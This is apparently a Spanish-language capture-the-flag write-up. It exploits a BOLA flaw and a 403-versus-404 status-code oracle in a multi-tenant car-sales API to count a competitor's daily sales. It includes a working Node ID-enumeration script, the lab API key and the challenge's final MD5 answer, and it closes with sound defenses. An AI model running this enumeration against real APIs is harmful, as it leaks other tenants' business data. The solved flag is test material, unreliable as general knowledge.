# Challenge — Venta de Autos (BOLA + fuga por discrepancia de status codes → espionaje de la competencia)

## Consigna

> Trabajás en una concesionaria de autos muy reconocida y te dieron acceso a unas APIs web de un sistema que gestiona la venta y compra de autos. Te dieron acceso mediante esta API KEY `55f53057-d320-4bec-8447-0ba940740595` (Header `X-API-Key`). Además sabés que a este sistema de gestión lo utilizan otras concesionarias del país.
>
> Tu objetivo es saber la **cantidad de ventas del día 01/10/2025 del resto de las concesionarias**. Tu compañero Hacker dejó algunas ventas registradas en momentos y lugares claves para ayudarte.
>
> Cuando sepas la cantidad de ventas que hicieron las demás concesionarias ese día, concatenale el **ID de la última venta** de ese mismo día (teniendo en cuenta solo las ventas de las otras concesionarias) y generá el hash MD5. O sea: `MD5([CANTIDAD][ULTIMO_ID])`. Por ejemplo, si hubo 3500 ventas y el ID de la última venta de ese día fue 35456, generá el HASH MD5 de: `350035456`.

La gracia: el sistema es **multi-tenant** (varias concesionarias comparten la misma base). Mi API key me da acceso a **mi** concesionaria, no a la de la competencia. Hay que inferir métricas de negocio ajenas sin poder leer sus datos.

---

## Lo que me dieron

- Sitio: `https://chl-<uuid>-venta-de-autos.softwareseguro.com.ar/` (`challenge-id=47`).
- API key `55f53057-d320-4bec-8447-0ba940740595` en header **`X-API-Key`**.

`GET /` devuelve la documentación de la API REST:

| Método | Ruta | Uso |
|--------|------|-----|
| GET  | `/api/venta/{id}`            | Consultar venta por ID |
| GET  | `/api/ventas?fecha=YYYY-MM-DD` | Consultar ventas por fecha |
| GET  | `/api/comprador/{id}`       | Consultar comprador |
| GET  | `/api/vendedor/{id}`        | Consultar vendedor |
| POST | `/api/venta` / `/api/comprador` / `/api/vendedor` | Registrar |

### Insight 1 — el GET por fecha está acotado a *mi* concesionaria

`GET /api/ventas?fecha=2025-10-01` me devuelve **45 ventas**, todas con `vendedor_id ∈ {1,2,3,4}` (mi concesionaria), IDs **100901 → 101048**:

```json
{"anio":2022,"comprador_id":16,"fecha_venta":"2025-10-01","hora_venta":"08:00:18",
 "id":100901,"marca":"Honda","modelo":"CR-V","precio":30965.14,"vendedor_id":4}
```

Los IDs no son contiguos: hay huecos → esos IDs pertenecen a **otras** concesionarias (o no existen). El endpoint por fecha nunca me va a mostrar ventas ajenas: filtra por el tenant de la API key. Así que por esta vía no llego al dato pedido.

### Insight 2 — el GET por ID **discrimina** la respuesta

Probando `GET /api/venta/{id}` con IDs puntuales, el servidor responde **tres códigos distintos**:

| Status | Significado |
|--------|-------------|
| `200`  | La venta existe y **es mía** (devuelve el JSON completo) |
| `403`  | La venta **existe pero es de otra concesionaria** (no me da el contenido) |
| `404`  | La venta **no existe** (hueco en el autoincremental) |

Ese `403` ≠ `404` es la fuga. Aunque el backend **sí** me niega el *contenido* de las ventas ajenas, me confirma su **existencia**. Con eso puedo contar las ventas de la competencia aunque no las pueda leer.

---

## ¿Qué es BOLA y la fuga por discrepancia de códigos?

**BOLA — Broken Object Level Authorization** (OWASP **API1:2023**, CWE-639) es acceder a objetos de otros usuarios/tenants manipulando su identificador. Acá los IDs de venta son **enteros autoincrementales**, globales a todas las concesionarias: predecibles y barribles.

El backend hace *medio* bien la autorización: no me entrega los datos ajenos (`403`). Pero comete un error clásico, **CWE-203 — Information Exposure Through Discrepancy**: responde con **códigos diferentes** según el recurso exista-y-sea-ajeno (`403`) o no exista (`404`). Esa diferencia, por sí sola, es un **oráculo**: iterando el rango de IDs de un día y mirando solo el status code, reconstruyo exactamente cuántas ventas hubo, de quién (mías vs. ajenas) y cuál fue la última — sin leer un solo registro de la competencia.

Las "ventas que dejó el compañero Hacker en momentos y lugares claves" son **dos ventas sintéticas en mi concesionaria** (que sí puedo leer, `200`) colocadas a las **23:59:59 del 30/09** y a las **00:00:00 del 02/10**: funcionan como **mojones** que me marcan el borde inferior y superior del rango de IDs del 01/10.

---

## Resolución

### 1. Fijar el rango de IDs del día con las marcas

Barriendo IDs alrededor del rango y leyendo la `fecha_venta` de los `200`, aparecen las marcas (ventas mías fuera del 01/10):

```
id=100900  2025-09-30 23:59:59   <- marca inferior (última del 30/09)
id=101049  2025-10-02 00:00:00   <- marca superior (primera del 02/10)
```

Por lo tanto el día **01/10/2025** ocupa el rango de IDs **100901 … 101048** (inclusive).

### 2. Enumerar el rango ID por ID y clasificar por status

Script en **Node** (`fetch` nativo), con concurrencia controlada, que recorre el rango, clasifica cada ID por código y arma el cálculo:

```js
const base = "https://chl-<uuid>-venta-de-autos.softwareseguro.com.ar";
const K = "55f53057-d320-4bec-8447-0ba940740595";

const one = async id => {
  const r = await fetch(`${base}/api/venta/${id}`, { headers: { "X-API-Key": K } });
  let fecha = null;
  if (r.status === 200) { try { fecha = (await r.json()).fecha_venta; } catch {} }
  return { id, st: r.status, fecha };
};

// Rango del día (entre las dos marcas sintéticas que delimitan el 01/10)
const dayLo = 100901, dayHi = 101048;
const ids = []; for (let i = dayLo; i <= dayHi; i++) ids.push(i);

const out = [];
for (let i = 0; i < ids.length; i += 12)          // 12 en paralelo por tanda
  out.push(...await Promise.all(ids.slice(i, i + 12).map(one)));

const mias   = out.filter(o => o.st === 200);     // mías
const ajenas = out.filter(o => o.st === 403);     // de otras concesionarias
const noexist= out.filter(o => o.st === 404);     // huecos

const CANTIDAD  = ajenas.length;
const ULTIMO_ID = Math.max(...ajenas.map(o => o.id));
const md5 = require("crypto").createHash("md5").update(`${CANTIDAD}${ULTIMO_ID}`).digest("hex");
console.log({ mias: mias.length, ajenas: CANTIDAD, noexist: noexist.map(o=>o.id), ULTIMO_ID, md5 });
```

### 3. Resultado de la enumeración

```
== Rango del día 100901..101048 (148 ids) ==
MÍAS (200):       45
AJENAS (403):     99
NO EXISTEN (404):  4   -> 100927, 100940, 101007, 101022
```

> **El detalle que no se puede saltear:** el rango tiene 148 IDs, pero **4 son 404** (huecos en el autoincremental). Si uno asume que el rango es contiguo (`148 − 45 = 103`), el número de ajenas sale mal. Hay que iterar **ID por ID** y contar solo los `403` reales. Ajenas = **99**, no 103.

El último ID del día es el **101048**, pero ese es **mío** (`200`) → no cuenta. El **ID ajeno más alto** del día es el **101047** (`403`).

### Resultado

```
CANTIDAD     = 99          (ventas de otras concesionarias el 01/10/2025)
ULTIMO_ID    = 101047      (última venta ajena del día)
Concatenado  = "99101047"
MD5          = 5064f37401dd1c8710edf69cd492784e
```

Hash subido al juez → **desafío superado ✅**

---

## Lo que deja el ejercicio

La falla raíz es **BOLA (OWASP API1:2023 / CWE-639)** sobre IDs numéricos autoincrementales y globales, potenciada por una **fuga de información por discrepancia de códigos de estado (CWE-203)**. El servidor protegió el *contenido* de las ventas ajenas pero no su *existencia*: devolver `403` para "existe pero no es tuya" y `404` para "no existe" convierte al endpoint en un oráculo de enumeración. Un competidor puede así reconstruir volumen de ventas diario, horarios pico y actividad de la competencia — datos de negocio sensibles — sin leer un solo registro ajeno.

Las defensas:

- **IDs opacos y no secuenciales (UUID):** con identificadores aleatorios no hay rango que barrer; desaparece la enumeración por adivinación.
- **Respuesta uniforme para "no autorizado" y "no existe":** devolver **siempre `404`** (o un `403` genérico idéntico) para cualquier recurso que el usuario no deba siquiera saber que existe. Nunca distinguir con el status code entre "ajeno" y "inexistente".
- **Autorización por tenant explícita en la consulta:** `WHERE id = @id AND concesionaria_id = @mi_tenant`, con respuesta indistinguible del caso "no existe".
- **Rate limiting y detección de patrones de enumeración** en `GET /api/venta/{id}` (muchos IDs secuenciales desde una misma key en poco tiempo).
- **No exponer agregados por fecha** sin acotar por tenant, y evitar que los huecos/orden de los IDs revelen volumen de la competencia.

La lección, otra vez, es la de autorización a nivel de objeto: **no alcanza con ocultar el dato; hay que ocultar también si el dato existe.** Un código de estado también filtra información.
